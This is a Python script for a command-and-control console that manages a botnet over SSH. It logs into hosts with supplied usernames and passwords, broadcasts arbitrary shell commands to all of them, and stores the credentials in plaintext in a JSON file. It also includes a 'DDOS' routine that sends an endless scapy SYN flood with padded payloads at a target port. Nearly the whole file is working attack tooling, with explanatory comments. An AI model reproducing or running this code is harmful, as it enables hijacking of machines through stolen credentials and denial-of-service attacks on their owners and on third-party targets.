import sys
from colorama import Fore
# Imports pxssh for handling SSH connections.
from pexpect import pxssh
import os
from scapy.all import *
import json

def display_menu():
    print("1. List Bots")
    print("2. Run command")
    print("3. clear")
    print("4. Add Bot")
    print("5. DDOS")
    print("6. Exit")

# Defines the connect_ssh function to establish an SSH connection.
def connect_ssh(host, port, user, password):
    try:
        # Creates an instance of pxssh.
        s = pxssh.pxssh()
        # Attempts to log in to the SSH server.
        s.login(host, user, password, port=port)
        # Returns the SSH session object if successful.
        return s
    # Catches any exceptions.
    except Exception as e:
        print(e)
        # Prints an error message if the connection fails.
        print(Fore.RED + f"[!] Error connecting to {host}")
        return None

# Defines the add_client function to add a new bot.
def add_client(host, port, user, password):
    session = connect_ssh(host, port, user, password)
    # Checks if the connection was successful.
    if session:
        # Creates a dictionary with the bot's details.
        client_info = {"host": host, "port": port, "user": user, "password": password, "session": session}
        # Adds the bot to the botnet list.
        botnet.append(client_info)
        # Prints a success message.
        print(Fore.GREEN + "[+] Bot added successfully.")
    # Connection failed
    else:
        print(Fore.RED + "[!] Failed to add bot. The bot will not be added to the botnet list.")

# Defines the send_command function to send a command to the SSH session
def send_command(session, cmd):
    # Sends the command to the session.
    session.sendline(cmd)
    # Waits for the command to complete.
    session.prompt()
    # Returns the command output.
    return session.before

# Defines the botnet_command function to send a command to all bots.
def botnet_command(command):
    # Iterates through each bot in the botnet.
    for client in botnet:
        if "session" in client: # Checks if the bot has an active session.
            session = client["session"] # Retrieves the session object.
            # Sends the command and gets the output.
            output = send_command(session, command)
            # Prints the bot's host
            print(f"[+] Output from " + client["host"])
            # Prints the command output.
            print("<<< " + output.decode())
        # If no session is found.
        else:
            # Prints an error message.
            print(Fore.RED + f"[!] Error: No session found for {client['host']}")

        
# Defines the ask_for_command function to prompt for a command to run.
def ask_for_command():
    while True:
        # Checks if the botnet list is empty.
        if not botnet:
            print(Fore.RED + "[!] Error: No bots available.")
            break
        # Prompts for a command.
        run = input(Fore.GREEN + "Enter a command to run (or type 'exit' to return to menu): ")
        # Checks if the command is 'exit'.
        if run.lower() == "exit":
            break
        botnet_command(run)

def clear():
    os.system("clear")

# Defines the load_botnet function to load the botnet from a file.
def load_botnet():
    # Declares botnet as a global variable.
    global botnet
    # Clears the current botnet list.
    botnet = []
    try:
        # Opens the 'botnet.json' file for reading
        with open("botnet.json", "r") as f:
            # Loads the botnet data from the file.
            botnet_data = json.load(f)
            # Iterates through each bot's data.
            for client_data in botnet_data:
                # Reconnects to the SSH server 
                session = connect_ssh(client_data['host'], client_data['port'], client_data['user'], client_data['password'])
                if session:
                    # Adds the session to the bot's data.
                    client_data["session"] = session
                    # Adds the bot to the botnet list.
                    botnet.append(client_data)
                    print(Fore.GREEN + f"[+] Reconnected to bot {client_data['host']}")
                else:
                    print(Fore.RED + f"[!] Failed to reconnect to bot {client_data['host']}.")
    except FileNotFoundError:
        botnet = []


# Defines the save_botnet function to save the botnet to a file.
def save_botnet():
    # Creates a list of dictionaries with each bot's details.
    botnet_data = [{'host': client['host'], 'port': client['port'], 'user': client['user'], 'password': client['password']} for client in botnet]
    # Opens the 'botnet.json' file for writing.
    with open("botnet.json", "w") as f:
        # Writes the botnet data to the file.
        json.dump(botnet_data, f)


# Defines the command_for_all function to perform a DDOS attack.
def command_for_all():
    # Sets the target IP address.
    target_ip = ""
    # Sets the target port.
    target_port = 80
    # Creates an IP packet.
    ip = IP(dst=target_ip)
    # Creates a TCP packet with a random source port and SYN flag.
    tcp = TCP(sport=RandShort(), dport=target_port, flags="S")
    # Creates a raw payload of 1024 bytes.
    raw = Raw("X"*1024)
    # Combines the IP, TCP, and raw payload into one packet.
    p = ip / tcp / raw
    # Sends the packet in a loop, with verbose output.
    send(p, loop=1, verbose=1)

botnet = []
# Loads the botnet from the file.
load_botnet()

while True:
    print("")
    display_menu()
    option = input(Fore.YELLOW + "Enter any option: ")

    if option == "1":
        # Checks if the botnet list is not empty.
        if botnet:
            # Iterates through each bot in the botnet.
            for client in botnet:
                print(Fore.CYAN + str(client)) # Prints the bot's details.
        else:
            print(Fore.RED + "Botnet is empty.")

    elif option == "2":
        ask_for_command()

    elif option == "3":
        # clear terminal
        clear()
    
    elif option == "4":
        host = input("Enter the bot's ip address: ")
        port = int(input("Enter the bot's SSH port number: "))
        user = input("Enter the bot's username: ")
        password = input("Enter the bot's password: ")
        # Adds the bot to the botnet.
        add_client(host, port, user, password)
        # Saves botnet after adding
        save_botnet()

    elif option == "5":
        command_for_all()
    
    elif option == "6":
        # Saves botnet before exiting
        save_botnet()
        sys.exit(1)
    else:
        print("Invalid option. Please choose a valid one.")


# to run, first go terminal, type sudo systemctl start ssh, and run the code. sudo systemctl status ssh to confirm. Port can be 22 but verify by doing nmap (ip)